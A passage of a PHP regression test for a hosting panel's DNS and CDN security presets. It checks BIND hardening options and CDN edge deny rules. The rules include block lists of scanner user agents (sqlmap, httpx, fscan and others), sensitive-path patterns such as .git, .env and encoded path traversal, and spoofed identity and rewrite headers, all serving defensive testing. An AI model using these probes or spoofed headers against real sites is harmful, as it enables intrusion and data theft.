<?php
/**
 * CDN / DNS 预设安全保护 API 与 BIND 渲染回归。
 *
 * 覆盖：
 *   - BindAPI::renderNamedConf() 按 strict/balanced/off 输出递归关闭、AXFR
 *     禁止、version 隐藏、minimal-responses 与 RRL 限速（strict）；
 *   - DnspresetAPI::apply() 汇聚结果、skipped/pending、失败透传、非法模式拒绝；
 *   - CdnpresetAPI::apply() 对 CDN 同步站点套用 Web 预设 + 本机边缘防护表
 *     （方法/扫描器/敏感路径）+ 触发节点全量同步，幂等与部分失败如实汇报；
 *   - CdnpresetAPI::applyForNewVhost() 按 cdn_preset_mode 自动套用；
 *   - VhostDAO::listCdnSyncSiteNames() 单列查询；
 *   - 控制器/模板/建站钩子接线。
 */
$root = dirname(__DIR__, 2);
$web = $root . '/data/kangle/nodewww/webftp';

require_once __DIR__ . '/../../data/kangle/nodewww/webftp/framework/api.php';

if (!function_exists('load_lib')) {
	function load_lib($module)
	{
	}
}
if (!defined('DBPRE')) {
	define('DBPRE', '');
}

$GLOBALS['ext_api_calls'] = array();
$GLOBALS['ext_handlers'] = array();
$GLOBALS['ext_sites'] = array();
$GLOBALS['ext_setting_mode'] = '';
$GLOBALS['ext_dao_calls'] = array();

if (!function_exists('apicall')) {
	function apicall($module, $method, $args = null)
	{
		$GLOBALS['ext_api_calls'][] = array($module, $method, $args);
		$key = $module . '::' . $method;

		if (array_key_exists($key, $GLOBALS['ext_handlers'])) {
			$h = $GLOBALS['ext_handlers'][$key];
			return is_callable($h) ? call_user_func($h, $args) : $h;
		}

		if ($module === 'cdnPrimary' && $method === 'sync_all') {
			return array('success' => true, 'ok' => 1, 'total' => 1);
		}

		if ($module === 'bind' && $method === 'applySecurityPreset') {
			return array('ok' => true, 'changed' => true, 'skipped' => false, 'message' => 'ok');
		}

		return true;
	}
}
if (!function_exists('daocall')) {
	function daocall($module, $method, $args = null)
	{
		$GLOBALS['ext_dao_calls'][] = array($module, $method, $args);

		if ($module === 'vhost' && $method === 'listCdnSyncSiteNames') {
			return $GLOBALS['ext_sites'];
		}

		if ($module === 'setting' && $method === 'get') {
			return $GLOBALS['ext_setting_mode'];
		}

		return true;
	}
}

require_once __DIR__ . '/../../data/kangle/nodewww/webftp/framework/dao.php';
require_once __DIR__ . '/../../data/kangle/nodewww/webftp/framework/dao/vhost.dao.php';
require_once __DIR__ . '/../../data/kangle/nodewww/webftp/framework/api/bind.api.php';

class ExtEdgeFakeAccess
{
	private $key;

	public function __construct($vh = null, $access = 'request')
	{
		$GLOBALS['ext_access_ctor'][] = array($vh, $access);
		$this->key = ($access === 'response') ? 'ext_edge_resp_state' : 'ext_edge_state';

		if (!isset($GLOBALS[$this->key])) {
			$GLOBALS[$this->key] = array('tables' => array(), 'chains' => array());
		}
	}

	public function listTable($strict = false)
	{
		if (!empty($GLOBALS[$this->key]['fail_list'])) {
			return $strict ? false : array();
		}
		return array_keys($GLOBALS[$this->key]['tables']);
	}

	public function addTable($table)
	{
		$GLOBALS['ext_edge_calls'][] = array('addTable', $table);
		$GLOBALS[$this->key]['tables'][$table] = true;
		return true;
	}

	public function findChain($table, $name)
	{
		return !empty($GLOBALS[$this->key]['chains'][$table][$name]);
	}

	public function addChain($table, $arr, $models = null)
	{
		$GLOBALS['ext_edge_calls'][] = array('addChain', $table, $arr, $models);
		$name = isset($arr['name']) ? strval($arr['name']) : '';
		$GLOBALS[$this->key]['chains'][$table][$name] = array('arr' => $arr, 'models' => $models);
		return true;
	}

	public function editChain($table, $arr, $models = null)
	{
		$GLOBALS['ext_edge_calls'][] = array('editChain', $table, $arr, $models);
		$name = isset($arr['name']) ? strval($arr['name']) : '';
		$GLOBALS[$this->key]['chains'][$table][$name] = array('arr' => $arr, 'models' => $models);
		return true;
	}
}

if (!class_exists('Access')) {
	class Access extends ExtEdgeFakeAccess
	{
	}
}

$dnspresetFile = $web . '/framework/api/dnspreset.api.php';
$cdnpresetFile = $web . '/framework/api/cdnpreset.api.php';
if (is_file($dnspresetFile)) {
	require_once $dnspresetFile;
}
if (is_file($cdnpresetFile)) {
	require_once $cdnpresetFile;
}

class ExtVhostProbeDAO extends VhostDAO
{
	public $queries = array();
	public $rows = array();

	protected function executex($sql, $type = 'result')
	{
		$this->queries[] = $sql;
		return $this->rows;
	}
}

$pass = 0;
$fail = 0;
function ext_check($label, $actual, $expected = true)
{
	global $pass, $fail;
	if ($actual === $expected) {
		++$pass;
		echo "[PASS] $label\n";
	}
	else {
		++$fail;
		echo '[FAIL] ' . $label . ' expected=' . var_export($expected, true)
			. ' actual=' . var_export($actual, true) . "\n";
	}
}

/* ── 1. BindAPI named.conf 渲染 ── */
$bind = new BindAPI();
$key = 'secret "dGVzdGtleQ==";';
$strictConf = $bind->renderNamedConf($key, 'strict');
$balancedConf = $bind->renderNamedConf($key, 'balanced');
$offConf = $bind->renderNamedConf($key, '');
ext_check('严格 BIND 配置包含递归/查询/AXFR/版本/最小响应加固',
	strpos($strictConf, 'recursion no;') !== false
	&& strpos($strictConf, 'allow-recursion { none; };') !== false
	&& strpos($strictConf, 'allow-query { any; };') !== false
	&& strpos($strictConf, 'allow-transfer { none; };') !== false
	&& strpos($strictConf, 'version none;') !== false
	&& strpos($strictConf, 'minimal-responses yes;') !== false);
ext_check('严格/均衡 BIND 配置显式禁止动态更新防记录污染',
	strpos($strictConf, 'allow-update { none; };') !== false
	&& strpos($balancedConf, 'allow-update { none; };') !== false
	&& strpos($offConf, 'allow-update') === false);
ext_check('严格 BIND 配置禁用查询缓存与附加段缓存数据防 DNS 缓存污染',
	strpos($strictConf, 'allow-query-cache { none; };') !== false
	&& strpos($strictConf, 'additional-from-auth no;') !== false
	&& strpos($strictConf, 'additional-from-cache no;') !== false
	&& strpos($strictConf, 'max-cache-ttl 3600;') !== false
	&& strpos($strictConf, 'max-ncache-ttl 3600;') !== false);
ext_check('严格 BIND 配置压缩 ANY 响应与 UDP 报文，降低 DNS 放大风险',
	strpos($strictConf, 'minimal-any yes;') !== false
	&& strpos($strictConf, 'max-udp-size 1232;') !== false);
ext_check('严格 BIND 配置启用 RRL 响应限速',
	strpos($strictConf, 'rate-limit {') !== false
	&& strpos($strictConf, 'responses-per-second 5;') !== false
	&& strpos($strictConf, 'nxdomains-per-second 5;') !== false
	&& strpos($strictConf, 'slip 2;') !== false);
ext_check('严格 BIND 配置保留 rndc key/controls/include',
	strpos($strictConf, $key) !== false
	&& strpos($strictConf, 'controls {') !== false
	&& strpos($strictConf, 'include "/vhs/bind/etc/ip.conf";') !== false
	&& strpos($strictConf, 'record.conf') !== false);
ext_check('均衡配置有基础加固与防缓存污染但无 RRL/TTL 限制',
	strpos($balancedConf, 'recursion no;') !== false
	&& strpos($balancedConf, 'version none;') !== false
	&& strpos($balancedConf, 'minimal-responses yes;') !== false
	&& strpos($balancedConf, 'allow-query-cache { none; };') !== false
	&& strpos($balancedConf, 'additional-from-auth no;') !== false
	&& strpos($balancedConf, 'additional-from-cache no;') !== false
	&& strpos($balancedConf, 'max-cache-ttl') === false
	&& strpos($balancedConf, 'rate-limit {') === false);
ext_check('严格/均衡 BIND 配置均压缩 ANY 并限制 UDP 报文防 DNS 放大',
	strpos($strictConf, 'minimal-any yes;') !== false
	&& strpos($strictConf, 'max-udp-size 1232;') !== false
	&& strpos($balancedConf, 'minimal-any yes;') !== false
	&& strpos($balancedConf, 'max-udp-size 1232;') !== false);
ext_check('严格/均衡 BIND 配置限制 EDNS UDP 载荷避免分片放大与污染',
	strpos($strictConf, 'edns-udp-size 1232;') !== false
	&& strpos($balancedConf, 'edns-udp-size 1232;') !== false
	&& strpos($offConf, 'edns-udp-size') === false);
ext_check('严格/均衡 BIND 配置拒绝非授权 NOTIFY 并显式启用空区拦截',
	strpos($strictConf, 'allow-notify { none; };') !== false
	&& strpos($strictConf, 'empty-zones-enable yes;') !== false
	&& strpos($balancedConf, 'allow-notify { none; };') !== false
	&& strpos($balancedConf, 'empty-zones-enable yes;') !== false
	&& strpos($offConf, 'allow-notify') === false
	&& strpos($offConf, 'empty-zones-enable') === false);
ext_check('严格/均衡 BIND 禁止 rndc 动态新增区域防非授权区域注入',
	strpos($strictConf, 'allow-new-zones no;') !== false
	&& strpos($balancedConf, 'allow-new-zones no;') !== false
	&& strpos($offConf, 'allow-new-zones') === false);
ext_check('严格/均衡 BIND 隐藏 server-id（hostname.bind/id.server）防主机指纹泄露',
	strpos($strictConf, 'server-id none;') !== false
	&& strpos($balancedConf, 'server-id none;') !== false
	&& strpos($offConf, 'server-id') === false);
ext_check('off/基线保持原有 allow-transfer 127.0.0.1 行为',
	strpos($offConf, 'allow-transfer  { 127.0.0.1; };') !== false
	&& strpos($offConf, 'allow-query { any; };') === false
	&& strpos($offConf, 'allow-query-cache') === false
	&& strpos($offConf, 'additional-from-auth') === false
	&& strpos($offConf, 'rate-limit {') === false);

/* rndc TSIG 算法：空目录新配置默认 hmac-sha256；已有 rndc.conf 保留原算法避免失联 */
$rndcTmp = sys_get_temp_dir() . '/np-rndc-' . getmypid() . '-' . mt_rand(1000, 9999);
@mkdir($rndcTmp, 0700, true);
$bindRndcNew = new BindAPI();
$bindRndcOld = new BindAPI();
$rpDir = new ReflectionProperty('BindAPI', 'domain_config_dir');
$rpDir->setAccessible(true);
$rpDir->setValue($bindRndcNew, $rndcTmp . '/');
$rpDir->setValue($bindRndcOld, $rndcTmp . '/');
$rndcDefaultConf = $bindRndcNew->renderNamedConf($key, 'strict');
ext_check('rndc TSIG 默认使用 hmac-sha256 替代弱 MD5',
	strpos($rndcDefaultConf, 'algorithm hmac-sha256;') !== false
	&& strpos($rndcDefaultConf, 'algorithm hmac-md5;') === false);
$rndcLegacy = "key \"rndc-key\" {\r\n\talgorithm hmac-md5;\r\n\tsecret \"x\";\r\n};\r\n";
@file_put_contents($rndcTmp . '/rndc.conf', $rndcLegacy);
$rndcOldConf = $bindRndcOld->renderNamedConf($key, 'strict');
$rpGen = new ReflectionMethod('BindAPI', 'generateRndcConf');
$rpGen->setAccessible(true);
$rndcGenOk = $rpGen->invoke($bindRndcOld, $key);
$rndcNewText = (string) @file_get_contents($rndcTmp . '/rndc.conf');
@unlink($rndcTmp . '/rndc.conf');
@rmdir($rndcTmp);
ext_check('已有 rndc.conf 为 hmac-md5 时 named.conf 保持同算法，新生成改用 hmac-sha256',
	strpos($rndcOldConf, 'algorithm hmac-md5;') !== false
	&& $rndcGenOk === true
	&& strpos($rndcNewText, 'algorithm hmac-sha256;') !== false
	&& strpos($rndcNewText, 'algorithm hmac-md5;') === false);

/* ── 2. DnspresetAPI ── */
ext_check('dnspreset.api.php 存在', is_file($dnspresetFile));
ext_check('cdnpreset.api.php 存在', is_file($cdnpresetFile));

if (class_exists('DnspresetAPI')) {
	$dns = new DnspresetAPI();
	$dp = $dns->presets();
	ext_check('DNS 预设包含 strict/balanced', isset($dp['strict'], $dp['balanced']));
	ext_check('DNS 严格预设功能列表含 RRL/防递归/隐藏版本/防缓存污染/TTL 限制',
		isset($dp['strict']['features'])
		&& in_array('rate_limit', $dp['strict']['features'], true)
		&& in_array('recursion_off', $dp['strict']['features'], true)
		&& in_array('hide_version', $dp['strict']['features'], true)
		&& in_array('cache_pollution_guard', $dp['strict']['features'], true)
		&& in_array('cache_ttl_cap', $dp['strict']['features'], true)
		&& in_array('update_restrict', $dp['strict']['features'], true)
		&& in_array('amplification_guard', $dp['strict']['features'], true));
	ext_check('DNS 均衡预设不含 RRL/TTL 限制但含防缓存污染/禁更新/防放大',
		isset($dp['balanced']['features'])
		&& !in_array('rate_limit', $dp['balanced']['features'], true)
		&& !in_array('cache_ttl_cap', $dp['balanced']['features'], true)
		&& in_array('cache_pollution_guard', $dp['balanced']['features'], true)
		&& in_array('update_restrict', $dp['balanced']['features'], true)
		&& in_array('transfer_restrict', $dp['balanced']['features'], true)
		&& in_array('amplification_guard', $dp['balanced']['features'], true));

	$GLOBALS['ext_api_calls'] = array();
	$GLOBALS['ext_handlers']['bind::applySecurityPreset'] = array(
		'ok' => true, 'changed' => true, 'skipped' => false, 'message' => 'DNS 预设已应用',
	);
	$r = $dns->apply('strict');
	ext_check('DNS 严格应用成功透传结果',
		is_array($r) && !empty($r['ok']) && !empty($r['changed']) && $r['mode'] === 'strict');
	ext_check('DNS 应用调用 bind.applySecurityPreset(strict)',
		count($GLOBALS['ext_api_calls']) === 1
		&& $GLOBALS['ext_api_calls'][0][0] === 'bind'
		&& $GLOBALS['ext_api_calls'][0][1] === 'applySecurityPreset'
		&& $GLOBALS['ext_api_calls'][0][2] === array('strict'));

	$GLOBALS['ext_handlers']['bind::applySecurityPreset'] = array(
		'ok' => true, 'changed' => false, 'skipped' => true, 'message' => 'BIND 尚未初始化，预设策略将在初始化时生效',
	);
	$r = $dns->apply('balanced');
	ext_check('BIND 未安装/未初始化时返回 skipped/pending 成功',
		is_array($r) && !empty($r['ok']) && !empty($r['skipped']) && empty($r['changed'])
		&& strpos($r['message'], '尚未初始化') !== false);

	$GLOBALS['ext_handlers']['bind::applySecurityPreset'] = array(
		'ok' => false, 'changed' => false, 'skipped' => false, 'errors' => array('named-checkconf 校验失败'),
	);
	$r = $dns->apply('strict');
	ext_check('BIND 校验失败时 DNS 预设返回失败与错误详情',
		is_array($r) && empty($r['ok']) && !empty($r['errors'])
		&& strpos(implode(' ', $r['errors']), 'named-checkconf') !== false);

	$GLOBALS['ext_api_calls'] = array();
	$GLOBALS['ext_handlers']['bind::applySecurityPreset'] = false;
	$r = $dns->apply('strict');
	ext_check('BIND 服务不可用时返回失败', is_array($r) && empty($r['ok']) && !empty($r['errors']));
	$GLOBALS['ext_api_calls'] = array();
	$r = $dns->apply('turbo');
	ext_check('未知 DNS 预设模式被拒绝且不调用 BIND',
		is_array($r) && empty($r['ok']) && count($GLOBALS['ext_api_calls']) === 0);
}

/* ── 3. VhostDAO::listCdnSyncSiteNames ── */
ext_check('VhostDAO 提供 listCdnSyncSiteNames()', method_exists('VhostDAO', 'listCdnSyncSiteNames'));
if (method_exists('VhostDAO', 'listCdnSyncSiteNames')) {
	$dao = new ExtVhostProbeDAO();
	$dao->rows = array(array('name' => 's1'), array('name' => 's2'), array('name' => ''), array('x' => 1), 'bad');
	$names = $dao->listCdnSyncSiteNames();
	ext_check('CDN 同步站点名列表去空并跳过畸形行', $names === array('s1', 's2'));
	$sql = count($dao->queries) === 1 ? $dao->queries[0] : '';
	ext_check('只查 name 列并排除 @ 内部主机',
		preg_match('/^\s*SELECT\s+`?name`?(?:\s+AS\s+`?name`?)?\s+FROM\s+/i', $sql) === 1
		&& stripos($sql, "substr(`name`,0,1)!='@'") !== false);
	$dao->rows = false;
	ext_check('查询失败返回空数组', $dao->listCdnSyncSiteNames() === array());
}

/* ── 4. CdnpresetAPI ── */
if (class_exists('CdnpresetAPI')) {
	$cdn = new CdnpresetAPI();
	$cp = $cdn->presets();
	ext_check('CDN 预设包含 strict/balanced 且映射到 Web 预设档位',
		isset($cp['strict'], $cp['balanced'])
		&& $cp['strict']['web_mode'] === 'strict'
		&& $cp['balanced']['web_mode'] === 'balanced');

	$GLOBALS['ext_sites'] = array();
	foreach (array('ext_edge_state', 'ext_edge_resp_state') as $key) {
		$GLOBALS['ext_edge_state'] = $GLOBALS['ext_edge_resp_state'] = array('tables' => array(), 'chains' => array());
		$GLOBALS[$key]['fail_list'] = true;
		$GLOBALS['ext_edge_calls'] = $GLOBALS['ext_api_calls'] = array();
		$failed = $cdn->apply('strict');
		ext_check($key . ' 读取失败不写入请求或响应防护、不同步',
			!$failed['ok'] && !$failed['changed'] && !empty($failed['errors'])
			&& array_unique($failed['edge']) === array('trace' => 'failed')
			&& !$GLOBALS['ext_edge_calls'] && !$GLOBALS['ext_api_calls']);
	}
	unset($GLOBALS['ext_edge_resp_state']);
	$GLOBALS['ext_sites'] = array('site1', 'site2');
	$GLOBALS['ext_edge_state'] = array('tables' => array(), 'chains' => array());
	$GLOBALS['ext_edge_calls'] = array();
	$GLOBALS['ext_access_ctor'] = array();
	$GLOBALS['ext_api_calls'] = array();
	$GLOBALS['ext_handlers']['secpreset::applyToVhost'] = function ($args) {
		if ($args[0] === 'site1') {
			return array('ok' => true, 'changed' => true,
				'features' => array_fill_keys(array('anticc', 'sql', 'upload', 'vcs', 'env', 'backup', 'ip_rate', 'methods', 'scanners'), 'applied'));
		}
		return array('ok' => true, 'changed' => false,
			'features' => array_fill_keys(array('anticc', 'sql', 'upload', 'vcs', 'env', 'backup', 'ip_rate', 'methods', 'scanners'), 'skipped'));
	};
	$GLOBALS['ext_handlers']['cdnPrimary::sync_all'] = array('success' => true, 'ok' => 1, 'total' => 1);

	$r = $cdn->apply('strict');
	ext_check('CDN 严格应用汇总 2 站点成功并标记 changed',
		is_array($r) && !empty($r['ok']) && !empty($r['changed'])
		&& intval($r['sites_ok']) === 2 && intval($r['sites_failed']) === 0);
	ext_check('CDN 预设聚合站点 features + 边缘防护 features',
		intval($r['features_applied']) === 25 && intval($r['features_skipped']) === 9);
	$siteCalls = 0;
	foreach ($GLOBALS['ext_api_calls'] as $c) {
		if ($c[0] === 'secpreset' && $c[1] === 'applyToVhost' && is_array($c[2]) && count($c[2]) === 2 && $c[2][1] === 'strict') {
			++$siteCalls;
		}
	}
	ext_check('CDN 预设对每个同步站点调用 secpreset.applyToVhost(strict)', $siteCalls === 2);
	ext_check('CDN 预设触发一次 cdnPrimary.sync_all',
		count(array_filter($GLOBALS['ext_api_calls'], function ($c) {
			return $c[0] === 'cdnPrimary' && $c[1] === 'sync_all';
		})) === 1);

	$edgeTable = false;
	$mount = null;
	$edgeChains = array();
	foreach ($GLOBALS['ext_edge_calls'] as $call) {
		if ($call[0] === 'addTable' && $call[1] === '!sec_cdn_edge') {
			$edgeTable = true;
		}
		if ($call[0] === 'addChain') {
			$t = $call[1];
			$a = $call[2];
			$m = $call[3];
			if ($t === 'BEGIN' && isset($a['name']) && $a['name'] === '!sec_cdn_edge') {
				$mount = $a;
			}
			else {
				$key = isset($a['name']) ? $a['name'] : $t;
				$edgeChains[$key] = array('table' => $t, 'arr' => $a, 'models' => $m);
			}
		}
	}
	ext_check('CDN 边缘防护表创建并挂载 BEGIN',
		$edgeTable && is_array($mount) && $mount['action'] === 'table:!sec_cdn_edge');
	ext_check('CDN 边缘防护拒绝 TRACE/TRACK/CONNECT 方法',
		isset($edgeChains['secpreset_cdn_method_trace_v1'], $edgeChains['secpreset_cdn_method_track_v1'], $edgeChains['secpreset_cdn_method_connect_v1'])
		&& $edgeChains['secpreset_cdn_method_trace_v1']['models']['acl_meth']['meth'] === 'TRACE'
		&& $edgeChains['secpreset_cdn_method_track_v1']['models']['acl_meth']['meth'] === 'TRACK'
		&& $edgeChains['secpreset_cdn_method_connect_v1']['models']['acl_meth']['meth'] === 'CONNECT');
ext_check('CDN 边缘防护拒绝 WebDAV 方法 PROPFIND/PROPPATCH/MKCOL/LOCK/UNLOCK',
	isset($edgeChains['secpreset_cdn_method_propfind_v1'], $edgeChains['secpreset_cdn_method_proppatch_v1'],
		$edgeChains['secpreset_cdn_method_mkcol_v1'], $edgeChains['secpreset_cdn_method_lock_v1'],
		$edgeChains['secpreset_cdn_method_unlock_v1'])
	&& $edgeChains['secpreset_cdn_method_propfind_v1']['arr']['action'] === 'deny'
	&& $edgeChains['secpreset_cdn_method_propfind_v1']['models']['acl_meth']['meth'] === 'PROPFIND'
	&& $edgeChains['secpreset_cdn_method_proppatch_v1']['models']['acl_meth']['meth'] === 'PROPPATCH'
	&& $edgeChains['secpreset_cdn_method_mkcol_v1']['models']['acl_meth']['meth'] === 'MKCOL'
	&& $edgeChains['secpreset_cdn_method_lock_v1']['models']['acl_meth']['meth'] === 'LOCK'
	&& $edgeChains['secpreset_cdn_method_unlock_v1']['models']['acl_meth']['meth'] === 'UNLOCK');
	ext_check('CDN 边缘拒绝 WebDAV 扩展方法 COPY/MOVE/MKACTIVITY/CHECKOUT/MERGE',
		isset($edgeChains['secpreset_cdn_method_copy_v1'], $edgeChains['secpreset_cdn_method_move_v1'],
			$edgeChains['secpreset_cdn_method_mkactivity_v1'], $edgeChains['secpreset_cdn_method_checkout_v1'],
			$edgeChains['secpreset_cdn_method_merge_v1'])
		&& $edgeChains['secpreset_cdn_method_copy_v1']['models']['acl_meth']['meth'] === 'COPY'
		&& $edgeChains['secpreset_cdn_method_move_v1']['models']['acl_meth']['meth'] === 'MOVE'
		&& $edgeChains['secpreset_cdn_method_mkactivity_v1']['models']['acl_meth']['meth'] === 'MKACTIVITY'
		&& $edgeChains['secpreset_cdn_method_checkout_v1']['models']['acl_meth']['meth'] === 'CHECKOUT'
		&& $edgeChains['secpreset_cdn_method_merge_v1']['models']['acl_meth']['meth'] === 'MERGE');
	ext_check('CDN 边缘拒绝 WebDAV/DAV 扩展方法 REPORT/SEARCH/ACL',
		isset($edgeChains['secpreset_cdn_method_report_v1'], $edgeChains['secpreset_cdn_method_search_v1'], $edgeChains['secpreset_cdn_method_acl_v1'])
		&& $edgeChains['secpreset_cdn_method_report_v1']['arr']['action'] === 'deny'
		&& $edgeChains['secpreset_cdn_method_report_v1']['models']['acl_meth']['meth'] === 'REPORT'
		&& $edgeChains['secpreset_cdn_method_search_v1']['models']['acl_meth']['meth'] === 'SEARCH'
		&& $edgeChains['secpreset_cdn_method_acl_v1']['models']['acl_meth']['meth'] === 'ACL');
	ext_check('CDN 边缘拒绝缓存管理方法 PURGE/BAN',
		isset($edgeChains['secpreset_cdn_method_purge_v1'], $edgeChains['secpreset_cdn_method_ban_v1'])
		&& $edgeChains['secpreset_cdn_method_purge_v1']['arr']['action'] === 'deny'
		&& $edgeChains['secpreset_cdn_method_purge_v1']['models']['acl_meth']['meth'] === 'PURGE'
		&& $edgeChains['secpreset_cdn_method_ban_v1']['arr']['action'] === 'deny'
		&& $edgeChains['secpreset_cdn_method_ban_v1']['models']['acl_meth']['meth'] === 'BAN');
	ext_check('CDN 边缘防护拒绝扫描器 UA、敏感路径与编码路径穿越污染',
		isset($edgeChains['secpreset_cdn_scanner_v1'], $edgeChains['secpreset_cdn_paths_v1'])
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'sqlmap') !== false
		&& strpos($edgeChains['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'], '.git') !== false
		&& strpos($edgeChains['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'], '.env') !== false
		&& strpos($edgeChains['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'], '%2e%2e') !== false
		&& strpos($edgeChains['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'], '%252e') !== false
		&& strpos($edgeChains['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'], '%2e%2f') !== false
		&& strpos($edgeChains['secpreset_cdn_paths_v1']['models']['acl_reg_path']['path'], '%00') !== false);
	ext_check('CDN 扫描器 UA 规则同步扩展 katana/httpx/naabu/dnsx/gau/waybackurls',
		isset($edgeChains['secpreset_cdn_scanner_v1'])
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'katana') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'httpx') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'naabu') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'dnsx') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'gau') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'waybackurls') !== false
		&& preg_match('~' . $edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'] . '~i', 'Mozilla/5.0 (compatible; httpx/1.0)') === 1
		&& preg_match('~' . $edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'] . '~i', 'Mozilla/5.0 (compatible; katana/1.0)') === 1);
	ext_check('CDN 扫描器 UA 规则同步扩展 dirb/kiterunner/commix/hakrawler/wafw00f 等',
		isset($edgeChains['secpreset_cdn_scanner_v1'])
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'dirb') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'kiterunner') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'commix') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'hakrawler') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'wafw00f') !== false
		&& preg_match('~' . $edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'] . '~i', 'Mozilla/5.0 (compatible; kiterunner/1.0)') === 1);
	ext_check('CDN 扫描器 UA 同步扩展 fscan/afrog/goby/yakit/vulmap/rustscan',
		isset($edgeChains['secpreset_cdn_scanner_v1'])
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'fscan') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'afrog') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'goby') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'yakit') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'vulmap') !== false
		&& strpos($edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'], 'rustscan') !== false
		&& preg_match('~' . $edgeChains['secpreset_cdn_scanner_v1']['models']['acl_header']['val'] . '~i', 'Mozilla/5.0 (compatible; fscan/1.8)') === 1);
	ext_check('CDN 边缘防护拒绝污染型重写头 X-Original-URL / X-Rewrite-URL',
		isset($edgeChains['secpreset_cdn_poison_xorig_v1'], $edgeChains['secpreset_cdn_poison_xrewrite_v1'])
		&& $edgeChains['secpreset_cdn_poison_xorig_v1']['models']['acl_header']['header'] === 'X-Original-URL'
		&& $edgeChains['secpreset_cdn_poison_xrewrite_v1']['models']['acl_header']['header'] === 'X-Rewrite-URL');
	ext_check('CDN 边缘防护拒绝方法覆盖头与 Host 覆盖头',
		isset($edgeChains['secpreset_cdn_poison_xmethod_v1'], $edgeChains['secpreset_cdn_poison_xmethod2_v1'],
			$edgeChains['secpreset_cdn_poison_xhttpmethod_v1'], $edgeChains['secpreset_cdn_poison_xorighost_v1'])
		&& $edgeChains['secpreset_cdn_poison_xmethod_v1']['models']['acl_header']['header'] === 'X-HTTP-Method-Override'
		&& $edgeChains['secpreset_cdn_poison_xmethod2_v1']['models']['acl_header']['header'] === 'X-Method-Override'
		&& $edgeChains['secpreset_cdn_poison_xhttpmethod_v1']['models']['acl_header']['header'] === 'X-HTTP-Method'
		&& $edgeChains['secpreset_cdn_poison_xorighost_v1']['models']['acl_header']['header'] === 'X-Original-Host');
ext_check('CDN 边缘额外拒绝 X-Original-URI 重写污染头且聚合到已有特性',
	isset($edgeChains['secpreset_cdn_poison_xoriguri_v1'])
	&& $edgeChains['secpreset_cdn_poison_xoriguri_v1']['table'] === '!sec_cdn_edge'
	&& $edgeChains['secpreset_cdn_poison_xoriguri_v1']['models']['acl_header']['header'] === 'X-Original-URI');
	$round126Cdn = array(
		'secpreset_cdn_poison_proxy_v1' => 'Proxy',
		'secpreset_cdn_poison_xhosthdr_v1' => 'X-Host',
		'secpreset_cdn_poison_xhttphostoverride_v1' => 'X-HTTP-Host-Override',
		'secpreset_cdn_poison_xorigcookie_v1' => 'X-Original-Cookie',
		'secpreset_cdn_poison_xfwdcookie_v1' => 'X-Forwarded-Cookie',
		'secpreset_cdn_poison_xurlscheme_v1' => 'X-Url-Scheme',
		'secpreset_cdn_poison_xauthreqemail_v1' => 'X-Auth-Request-Email',
		'secpreset_cdn_poison_xauthreqgroups_v1' => 'X-Auth-Request-Groups',
		'secpreset_cdn_poison_xfwdgroups_v1' => 'X-Forwarded-Groups',
		'secpreset_cdn_poison_xfwdroles_v1' => 'X-Forwarded-Roles',
		'secpreset_cdn_poison_xmsprincipal_v1' => 'X-MS-CLIENT-PRINCIPAL',
		'secpreset_cdn_poison_xmsprincipalid_v1' => 'X-MS-CLIENT-PRINCIPAL-ID',
		'secpreset_cdn_poison_xamznoidc_v1' => 'X-Amzn-Oidc-Data',
		'secpreset_cdn_poison_xamzntoken_v1' => 'X-Amzn-Oidc-Access-Token',
		'secpreset_cdn_poison_xgoogiap_v1' => 'X-Goog-IAP-JWT-Assertion',
		'secpreset_cdn_poison_xgoogauthuser_v1' => 'X-Goog-Authenticated-User-Email',
	);
	$round126CdnOk = true;
	foreach ($round126Cdn as $chainName => $headerName) {
		if (!isset($edgeChains[$chainName])
			|| $edgeChains[$chainName]['table'] !== '!sec_cdn_edge'
			|| $edgeChains[$chainName]['arr']['action'] !== 'deny'
			|| !isset($edgeChains[$chainName]['models']['acl_header'])
			|| $edgeChains[$chainName]['models']['acl_header']['header'] !== $headerName
			|| intval($edgeChains[$chainName]['models']['acl_header']['regex']) !== 1
			|| intval($edgeChains[$chainName]['models']['acl_header']['nc']) !== 1
			|| $edgeChains[$chainName]['models']['acl_header']['val'] !== '.*') {
			$round126CdnOk = false;
		}
	}
	ext_check('CDN 边缘新增 HTTPoxy Proxy 与主机/Cookie/云认证伪造头拦截', $round126CdnOk);
	$round128Cdn = array(
		'secpreset_cdn_poison_proxyauth_v1' => 'Proxy-Authorization',
		'secpreset_cdn_poison_xsslclientcert_v1' => 'X-SSL-Client-Cert',
		'secpreset_cdn_poison_xsslclientverify_v1' => 'X-SSL-Client-Verify',
